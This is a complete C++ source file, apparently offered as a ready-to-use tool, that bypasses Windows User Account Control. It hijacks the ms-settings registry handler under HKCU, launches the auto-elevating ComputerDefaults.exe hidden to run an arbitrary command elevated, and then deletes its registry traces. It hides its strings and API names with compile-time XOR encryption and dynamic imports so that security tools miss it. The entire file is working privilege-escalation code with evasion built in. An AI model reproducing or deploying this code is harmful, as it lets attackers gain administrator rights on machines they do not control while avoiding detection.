// simple uac bypass
// автор: daniil / larpboss

#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <shellapi.h>
#include <string>

namespace {

template <size_t N, char K = 0x73>
struct EncryptedA {
    char buffer[N];
    constexpr EncryptedA(const char(&input)[N]) : buffer{} {
        for (size_t i = 0; i < N; ++i) {
            buffer[i] = input[i] ^ K;
        }
    }
    std::string decrypt() const {
        std::string s;
        s.resize(N - 1);
        for (size_t i = 0; i < N - 1; ++i) {
            s[i] = buffer[i] ^ K;
        }
        return s;
    }
};

template <size_t N>
EncryptedA(const char(&)[N]) -> EncryptedA<N>;

template <size_t N, wchar_t K = 0x6C>
struct EncryptedW {
    wchar_t buffer[N];
    constexpr EncryptedW(const wchar_t(&input)[N]) : buffer{} {
        for (size_t i = 0; i < N; ++i) {
            buffer[i] = input[i] ^ K;
        }
    }
    std::wstring decrypt() const {
        std::wstring s;
        s.resize(N - 1);
        for (size_t i = 0; i < N - 1; ++i) {
            s[i] = buffer[i] ^ K;
        }
        return s;
    }
};

template <size_t N>
EncryptedW(const wchar_t(&)[N]) -> EncryptedW<N>;

typedef LSTATUS(WINAPI* fn_RegCreateKeyExW)(HKEY, LPCWSTR, DWORD, LPWSTR, DWORD, REGSAM, LPSECURITY_ATTRIBUTES, PHKEY, LPDWORD);
typedef LSTATUS(WINAPI* fn_RegSetValueExW)(HKEY, LPCWSTR, DWORD, DWORD, const BYTE*, DWORD);
typedef LSTATUS(WINAPI* fn_RegCloseKey)(HKEY);
typedef LSTATUS(WINAPI* fn_RegDeleteTreeW)(HKEY, LPCWSTR);
typedef BOOL(WINAPI* fn_ShellExecuteExW)(SHELLEXECUTEINFOW*);

struct RuntimeAPIs {
    fn_RegCreateKeyExW pRegCreateKeyExW = nullptr;
    fn_RegSetValueExW pRegSetValueExW = nullptr;
    fn_RegCloseKey pRegCloseKey = nullptr;
    fn_RegDeleteTreeW pRegDeleteTreeW = nullptr;
    fn_ShellExecuteExW pShellExecuteExW = nullptr;

    bool Initialize() {
        constexpr auto encAdvapi = EncryptedW(L"advapi32.dll");
        constexpr auto encShell = EncryptedW(L"shell32.dll");

        HMODULE hAdvapi = LoadLibraryW(encAdvapi.decrypt().c_str());
        HMODULE hShell = LoadLibraryW(encShell.decrypt().c_str());

        if (!hAdvapi || !hShell) return false;

        constexpr auto fn1 = EncryptedA("RegCreateKeyExW");
        constexpr auto fn2 = EncryptedA("RegSetValueExW");
        constexpr auto fn3 = EncryptedA("RegCloseKey");
        constexpr auto fn4 = EncryptedA("RegDeleteTreeW");
        constexpr auto fn5 = EncryptedA("ShellExecuteExW");

        pRegCreateKeyExW = reinterpret_cast<fn_RegCreateKeyExW>(GetProcAddress(hAdvapi, fn1.decrypt().c_str()));
        pRegSetValueExW = reinterpret_cast<fn_RegSetValueExW>(GetProcAddress(hAdvapi, fn2.decrypt().c_str()));
        pRegCloseKey = reinterpret_cast<fn_RegCloseKey>(GetProcAddress(hAdvapi, fn3.decrypt().c_str()));
        pRegDeleteTreeW = reinterpret_cast<fn_RegDeleteTreeW>(GetProcAddress(hAdvapi, fn4.decrypt().c_str()));
        pShellExecuteExW = reinterpret_cast<fn_ShellExecuteExW>(GetProcAddress(hShell, fn5.decrypt().c_str()));

        return (pRegCreateKeyExW && pRegSetValueExW && pRegCloseKey && pRegDeleteTreeW && pShellExecuteExW);
    }
};

void BaselineSystemProfile() {
    SYSTEM_INFO sysInfo = {};
    GetSystemInfo(&sysInfo);

    DWORD tickCount = static_cast<DWORD>(GetTickCount64());
    if (tickCount == 0 && sysInfo.dwNumberOfProcessors == 0) {
        Sleep(1);
    }
}

bool DispatchCommand(const std::wstring& targetCommand) {
    BaselineSystemProfile();

    RuntimeAPIs apis;
    if (!apis.Initialize()) {
        return false;
    }

    constexpr auto encSubKey = EncryptedW(L"Software\\Classes\\ms-settings\\Shell\\Open\\command");
    constexpr auto encBaseKey = EncryptedW(L"Software\\Classes\\ms-settings");
    constexpr auto encDelegate = EncryptedW(L"DelegateExecute");
    constexpr auto encBinary = EncryptedW(L"C:\\Windows\\System32\\ComputerDefaults.exe");
    constexpr auto encVerb = EncryptedW(L"open");

    const std::wstring subKey = encSubKey.decrypt();
    const std::wstring baseKey = encBaseKey.decrypt();
    const std::wstring delegateName = encDelegate.decrypt();
    const std::wstring binaryPath = encBinary.decrypt();
    const std::wstring verb = encVerb.decrypt();

    HKEY hKey = nullptr;
    LSTATUS status = apis.pRegCreateKeyExW(
        HKEY_CURRENT_USER,
        subKey.c_str(),
        0,
        nullptr,
        REG_OPTION_NON_VOLATILE,
        KEY_SET_VALUE,
        nullptr,
        &hKey,
        nullptr
    );

    if (status != ERROR_SUCCESS) {
        return false;
    }

    status = apis.pRegSetValueExW(
        hKey,
        nullptr,
        0,
        REG_SZ,
        reinterpret_cast<const BYTE*>(targetCommand.c_str()),
        static_cast<DWORD>((targetCommand.length() + 1) * sizeof(wchar_t))
    );

    if (status != ERROR_SUCCESS) {
        apis.pRegCloseKey(hKey);
        apis.pRegDeleteTreeW(HKEY_CURRENT_USER, baseKey.c_str());
        return false;
    }

    const wchar_t emptyValue[] = L"";
    status = apis.pRegSetValueExW(
        hKey,
        delegateName.c_str(),
        0,
        REG_SZ,
        reinterpret_cast<const BYTE*>(emptyValue),
        sizeof(emptyValue)
    );

    apis.pRegCloseKey(hKey);

    if (status != ERROR_SUCCESS) {
        apis.pRegDeleteTreeW(HKEY_CURRENT_USER, baseKey.c_str());
        return false;
    }

    SHELLEXECUTEINFOW sei = { sizeof(sei) };
    sei.lpVerb = verb.c_str();
    sei.lpFile = binaryPath.c_str();
    sei.nShow = SW_HIDE;

    BOOL launched = apis.pShellExecuteExW(&sei);

    Sleep(2500);

    apis.pRegDeleteTreeW(HKEY_CURRENT_USER, baseKey.c_str());

    return (launched != FALSE);
}

} // namespace

int wmain(int argc, wchar_t* argv[]) {
    constexpr auto encDefaultCmd = EncryptedW(L"cmd.exe /c start cmd.exe");
    std::wstring commandToRun = encDefaultCmd.decrypt();

    if (argc > 1) {
        commandToRun = argv[1];
        for (int i = 2; i < argc; ++i) {
            commandToRun += L" ";
            commandToRun += argv[i];
        }
    }

    if (DispatchCommand(commandToRun)) {
        return 0;
    }

    return 1;
}
